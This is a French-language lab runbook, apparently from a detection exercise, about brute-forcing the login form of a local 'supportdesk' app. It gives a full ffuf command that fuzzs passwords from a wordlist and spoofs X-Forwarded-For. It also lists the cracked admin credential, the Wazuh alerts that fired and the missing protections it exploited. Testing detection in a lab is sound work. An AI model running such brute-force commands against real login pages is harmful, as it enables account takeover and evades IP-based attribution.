# Runbook -- Brute force

## Outils utilises
- ffuf (POST form fuzzing sur /login, avec header X-Forwarded-For)

## Commandes executees
```
./attacks/scripts/brute_force.sh
```
```
ffuf -u http://127.0.0.1:3000/login \
     -X POST \
     -d "email=admin@supportdesk.local&password=FUZZ" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -H "X-Forwarded-For: 203.0.113.42" \
     -w attacks/scripts/wordlists/mots.txt \
     -fr "error=1"
```

## Observations
- 102 mots de passe testes en quelques secondes.
- Mot de passe trouve : admin@supportdesk.local / Admin_123.
- Source IP loguee : 203.0.113.42 (via X-Forwarded-For).
- Dans les logs : une rafale d'auth_failure suivie d'un auth_success.
- L'application est restee disponible pendant toute l'attaque.

## Alertes Wazuh
| Regle | Niveau | Nombre | Description |
|-------|--------|--------|-------------|
| 100010 | 3 | <a mesurer> | Echec de connexion isole |
| 100011 | 10 | <a mesurer> | Brute force probable (5 echecs / 60s, meme IP) |

## Temps de detection
~2 secondes (seuil de 5 echecs en 60 s atteint rapidement).

## Faille exploitee
Le formulaire de login n'a aucune protection contre le brute force :
pas de limite de tentatives, pas de blocage, pas de captcha, pas de delai.
Faille aggravante : les mots de passe sont stockes en clair dans la base.